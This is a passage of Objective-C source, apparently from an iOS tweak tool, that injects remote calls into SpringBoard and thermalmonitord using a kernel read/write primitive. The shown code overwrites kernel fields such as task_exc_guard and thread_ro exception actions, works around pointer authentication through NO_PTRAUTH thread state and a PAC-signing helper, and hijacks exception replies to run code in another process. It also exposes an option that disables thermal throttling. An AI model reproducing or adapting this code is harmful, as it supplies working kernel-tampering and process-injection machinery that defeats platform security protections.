                &pacSigner, targetThread, targetOriginalOptions,
                exceptionPort, &returnException, &pendingActive,
                thermalOptions, progress, logger, &operationError);
        } else {
            actionPassed = RCDuoApplyGlassCleanup(
                &pacSigner, targetThread, targetOriginalOptions,
                exceptionPort, &returnException, &pendingActive,
                glassOptions, progress, logger, &operationError);
        }
    } else if (!operationError) {
        operationError = RCError(46, [NSString stringWithFormat:
            @"remote getpid preflight returned %d, expected %d",
            observedPID, springBoardPID]);
    }
    returnExceptionReplied = !pendingActive;
    if (pendingActive) {
        returnExceptionReceived = YES;
        validReturnTrap = returnException.exception == EXC_BAD_ACCESS &&
            returnException.codeCount >= 2 &&
            returnException.code[1] == UINT64_C(0x401);
        firstException.state = phaseOriginalState;
    } else {
        returnExceptionReceived = NO;
        validReturnTrap = NO;
    }

    // A second GUARD exception means the kernel rejected the modified first
    // reply. Never send the first exception's state as the reply to that
    // different exception. A normal 0x401 return trap gets the exact original
    // NO_PTRAUTH snapshot captured after the target machine flag was enabled.
    if (!pendingActive) goto cleanup;
    RCDuoThreadState restoreState = validReturnTrap ?
        firstException.state : returnException.state;
    if (validReturnTrap &&
        (!(restoreState.flags & RCArmThreadState64NoPtrauth) ||
         !restoreState.pc || restoreState.pc > kDuoUserVAMask ||
         !restoreState.sp || restoreState.sp > kDuoUserVAMask)) {
        operationError = RCError(168,
            @"final restore state was not the canonical NO_PTRAUTH snapshot");
        goto cleanup;
    }
    if (!RCWrite64(guardWordAddress, originalGuardWord, &operationError,
                   @"task_exc_guard restore")) goto cleanup;
    guardPatched = NO;
    if (!RCPrepareCrossProcessExceptionReply(
            targetThread, targetOriginalOptions, @"restore", logger,
            &operationError)) goto cleanup;
    RCLog(logger,
          @"RC DUO RESTORE fields=exact state=%@ handler=retained",
          validReturnTrap ? @"no-ptrauth-first-exception" :
                            @"second-exception-verbatim");
    if (!RCReplyException(&returnException, &restoreState, &operationError,
                          @"SpringBoard original state")) goto cleanup;
    returnExceptionReplied = YES;

    /* A rejected state reply re-delivers the 0x401 fault immediately. Keep
     * servicing the port long enough to prove that SpringBoard actually left
     * exception delivery instead of declaring success and causing a respring. */
    RCDuoExceptionMessage repeatedException = {0};
    if (RCWaitException(exceptionPort, &repeatedException, 750, NULL,
                        @"SpringBoard restore verification")) {
        returnException = repeatedException;
        returnExceptionReceived = YES;
        returnExceptionReplied = NO;
        operationError = RCError(169, [NSString stringWithFormat:
            @"final restore was rejected: exception=%u code0=0x%016llx code1=0x%016llx pc=0x%016llx",
            repeatedException.exception,
            repeatedException.codeCount ? repeatedException.code[0] : 0,
            repeatedException.codeCount >= 2 ? repeatedException.code[1] : 0,
            repeatedException.state.pc]);
        goto cleanup;
    }
    RCLog(logger, @"RC DUO RESTORE verified=1 repeat_exception=0");

    // All objects targeted by delayed models (dummy and PAC helpers included)
    // remain alive until this drain completes.  SpringBoard is already running
    // again, so an unload backlog cannot strand its oldest thread.
    if (!RCQuiesceTransport(180000, logger, &operationError,
                            @"post-target-resume")) goto cleanup;
    postTargetQuiesced = YES;

    if (!validReturnTrap) {
        operationError = RCError(61, [NSString stringWithFormat:
            @"remote dispatch did not reach 0x401: exception=%u code0=0x%016llx code1=0x%016llx",
            returnException.exception,
            returnException.codeCount ? returnException.code[0] : 0,
            returnException.codeCount >= 2 ? returnException.code[1] : 0]);
        goto cleanup;
    }
    RCLog(logger, @"RC DUO RESULT function=getpid value=%d expected=%d",
          observedPID, springBoardPID);

    if (observedPID != springBoardPID) {
        operationError = RCError(46, [NSString stringWithFormat:
            @"remote getpid returned %d, expected %d", observedPID,
            springBoardPID]);
        goto cleanup;
    }
    if (!actionPassed) {
        if (!operationError) {
            operationError = RCError(167,
                [NSString stringWithFormat:@"Duo RemoteCall %@ failed",
                                          actionName]);
        }
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO PASS function=%@ pid=%d thread=0x%016llx restore=state,fields,task-guard handler=retained replaceable_same_boot=1",
        actionName, observedPID, targetThread);
    success = YES;

cleanup:
    if (readSessionOpen) {
        NSError *sessionError = nil;
        if (RCReadSessionEnd(&sessionError,
                             @"remote-call cleanup")) {
            readSessionOpen = NO;
        } else if (!operationError) {
            operationError = sessionError;
        }
    }
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->postWakeScriptSequence &&
        !postWakeRestored) {
        NSError *restoreError = nil;
        if (RCDuoWorkerIOTRORestore(gRCDuoWorkerIO, &restoreError)) {
            postWakeRestored = YES;
            injectionPatched = NO;
            guardFieldsPatched = NO;
        } else if (!operationError) {
            operationError = restoreError;
        }
    }
    targetParked =
        (firstExceptionReceived && !firstExceptionReplied) ||
        (returnExceptionReceived && !returnExceptionReplied);
    // Once AST has been issued, an absent trap is not recoverable through the
    // slow carrier: the target may consume the bit while a read is in flight.
    // If a trap did arrive, the kernel-provided state below is the recovery.
    if (injectionPatched && !targetParked) {
        RCLog(logger,
            @"RC DUO CLEANUP target_quarantined=1 reason=not-parked ast_armed=1 reboot_required=1");
    }

    if (!injectionPatched && guardFieldsPatched &&
        (targetParked || !actionsMayBeInstalled)) {
        BOOL fieldsRestored =
            RCWrite64(machInfoAddress, originalMachInfo, NULL,
                      @"cleanup mach_exc info") &&
            RCWrite64(codeAddress, originalCode, NULL,
                      @"cleanup mach_exc code");
        if (fieldsRestored) guardFieldsPatched = NO;
    }
    if (!injectionPatched && guardPatched &&
        (targetParked || !actionsMayBeInstalled) &&
        !(firstExceptionReceived && !firstExceptionReplied &&
          !returnExceptionReceived)) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL,
                      @"cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger,
                  @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }

    // thread_set_exception_ports may replace and retire the captured threads_ro
    // allocation.  Never write the old targetTro+exc_actions after helper
    // completion.  Re-read the live thread_ro instead: if it still points at
    // our action, clear it and release the receive right.  Leaving a dead
    // exception port behind makes SpringBoard fault when this app exits.
    if (actionsMayBeInstalled && !targetParked && postTargetQuiesced) {
        uint64_t currentTro = 0, currentOwner = 0, currentTask = 0;
        uint64_t currentActions = 0;
        NSError *clearError = nil;
        BOOL snapshotOK =
            RCReadPointer(targetThread + o->thread_t_tro, &currentTro,
                          &clearError, @"cleanup current thread_ro") &&
            currentTro &&
            RCReadPointer(currentTro + o->thread_ro_owner, &currentOwner,
                          &clearError, @"cleanup current owner") &&
            RCReadPointer(currentTro + o->thread_ro_task, &currentTask,
                          &clearError, @"cleanup current task") &&
            currentOwner == targetThread && currentTask == targetTask &&
            RCRead64(currentTro + o->thread_ro_exc_actions, &currentActions,
                     &clearError, @"cleanup current actions");
        if (snapshotOK) {
            if (currentActions == 0 ||
                currentActions == originalActionsPointer) {
                handlerCleared = YES;
                RCLog(logger,
                    @"RC DUO CLEANUP handler_cleared=1 current_actions=0x%016llx already_original=1",
                    currentActions);
            } else if (RCWrite64(currentTro + o->thread_ro_exc_actions, 0,
                                 &clearError,
                                 @"cleanup clear exception handler")) {
                handlerCleared = YES;
                RCLog(logger,
                    @"RC DUO CLEANUP handler_cleared=1 current_actions=0x%016llx cleared=1",
                    currentActions);
            } else {
                RCLog(logger,
                    @"RC DUO CLEANUP handler_clear_failed=1 current_actions=0x%016llx error=%@",
                    currentActions,
                    clearError.localizedDescription ?: @"unknown");
            }
        } else {
            RCLog(logger,
                @"RC DUO CLEANUP handler_clear_failed=1 reason=current-thread-ro error=%@",
                clearError.localizedDescription ?: @"unknown");
        }
    }
    if (actionsMayBeInstalled && !handlerCleared) {
        RCLog(logger,
              @"RC DUO CLEANUP target_handler_retained=1 reason=threads-ro-rotated reboot_required=1");
    }
    if (!success && firstExceptionReceived && !firstExceptionReplied) {
        NSError *replyError = nil;
        if (!RCPrepareCrossProcessExceptionReply(
                targetThread, targetOriginalOptions, @"failure-first",
                logger, &replyError) ||
            !RCReplyException(&firstException, &firstException.state,
                              &replyError, @"failure restore")) {
            RCLog(logger, @"RC DUO CLEANUP reply_failed=%@",
                  replyError.localizedDescription ?: @"unknown");
        } else {
            firstExceptionReplied = YES;
            targetParked = NO;
        }
    }
    if (!success && returnExceptionReceived && !returnExceptionReplied) {
        NSError *replyError = nil;
        const RCDuoThreadState *failureState =
            (targetNoPtrauthEnabled && firstExceptionReceived &&
             (firstException.state.flags &
              RCArmThreadState64NoPtrauth)) ?
                &firstException.state : &returnException.state;
        if (RCPrepareCrossProcessExceptionReply(
                targetThread, targetOriginalOptions, @"failure-return",
                logger, &replyError) &&
            RCReplyException(&returnException, failureState,
                             &replyError, @"return failure restore")) {
            returnExceptionReplied = YES;
            targetParked = NO;
            RCLog(logger,
                @"RC DUO CLEANUP return_restored=%@",
                failureState == &firstException.state ?
                    @"no-ptrauth-original" : @"delivered-state");
        } else {
            RCLog(logger, @"RC DUO CLEANUP return_reply_failed=%@",
                  replyError.localizedDescription ?: @"unknown");
        }
    }
    if (!injectionPatched && guardPatched && !targetParked) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL,
                      @"post-reply cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger,
                  @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }
    if (pacSigner.optionsMarked && !targetParked) {
        if (RCWrite64(pacSigner.kernelThread + o->thread_options,
                      pacSigner.originalOptions, NULL,
                      @"cleanup PAC helper options")) {
            pacSigner.optionsMarked = NO;
        }
    }

    BOOL helperReleaseSafe = postTargetQuiesced;
    if (!targetParked && !helperReleaseSafe &&
        (MACH_PORT_VALID(dummyThreadMach) ||
         MACH_PORT_VALID(pacSigner.thread))) {
        helperReleaseSafe = RCQuiesceTransport(
            180000, logger, NULL, @"cleanup-helpers");
    }
    if (MACH_PORT_VALID(selfThreadMach)) {
        mach_port_deallocate(mach_task_self(), selfThreadMach);
    }
    if (MACH_PORT_VALID(dummyThreadMach)) {
        if (dummyMutexSafe && helperReleaseSafe) {
            thread_terminate(dummyThreadMach);
            mach_port_deallocate(mach_task_self(), dummyThreadMach);
        } else {
            RCLog(logger,
                @"RC DUO CLEANUP dummy_quarantined=1 reason=mutex-or-unload-unproven reboot_required=1");
        }
    }
    if (MACH_PORT_VALID(pacSigner.thread)) {
        if (helperReleaseSafe && !pacSigner.optionsMarked) {
            RCDestroyPACSigner(&pacSigner);
        } else {
            RCLog(logger,
                  @"RC DUO CLEANUP pac_signer_quarantined=1 reboot_required=1");
        }
    }
    if (!actionsMayBeInstalled || handlerCleared) RCDestroyPort(exceptionPort);
    if (!success && error) {
        *error = operationError ?: RCError(99, @"Duo RemoteCall failed");
    }
    if (!success) {
        RCLog(logger, @"RC DUO FAIL error=%@",
              operationError.localizedDescription ?: @"unknown");
    }
    return success;
}

BOOL krw_duo_apply_animation_speed(
    BOOL enabled, double openSpeed, double closeSpeed, BOOL syncHome,
    void (^progress)(NSInteger), krw_log_block_t logger, NSError **error) {
    RCDuoAnimSpeedOptions options = {
        .enabled = enabled,
        .openSpeed = openSpeed,
        .closeSpeed = closeSpeed,
        .syncHome = syncHome,
    };
    return RCRunDuoRemoteCall(&options, NULL, NULL, NULL, "SpringBoard",
                              progress, logger, error);
}

BOOL krw_duo_apply_wallpaper_zoom(
    BOOL enabled, BOOL ios18AppAnimation,
    void (^progress)(NSInteger), krw_log_block_t logger, NSError **error) {
    RCDuoWallpaperZoomOptions options = {
        .enabled = enabled,
        .ios18AppAnimation = ios18AppAnimation,
    };
    return RCRunDuoRemoteCall(NULL, &options, NULL, NULL, "SpringBoard",
                              progress, logger, error);
}

BOOL krw_duo_apply_glass_cleanup(
    BOOL removeRingShadow, BOOL removeHighlights,
    BOOL disableNotificationIconFlyIn, BOOL fullBloodedGlass,
    BOOL enableControlCenterAnimations,
    void (^progress)(NSInteger), krw_log_block_t logger, NSError **error) {
    RCDuoGlassCleanupOptions options = {
        .removeRingShadow = removeRingShadow,
        .removeHighlights = removeHighlights,
        .disableNotificationIconFlyIn = disableNotificationIconFlyIn,
        .fullBloodedGlass = fullBloodedGlass,
        .enableControlCenterAnimations = enableControlCenterAnimations,
    };
    return RCRunDuoRemoteCall(NULL, NULL, &options, NULL, "SpringBoard",
                              progress, logger, error);
}

BOOL krw_duo_apply_thermal_control(
    BOOL disableThermalThrottling,
    void (^progress)(NSInteger), krw_log_block_t logger, NSError **error) {
    RCDuoThermalOptions options = {
        .disableThermalThrottling = disableThermalThrottling,
    };
    return RCRunDuoRemoteCall(NULL, NULL, NULL, &options, "thermalmonitord",
                              progress, logger, error);
}
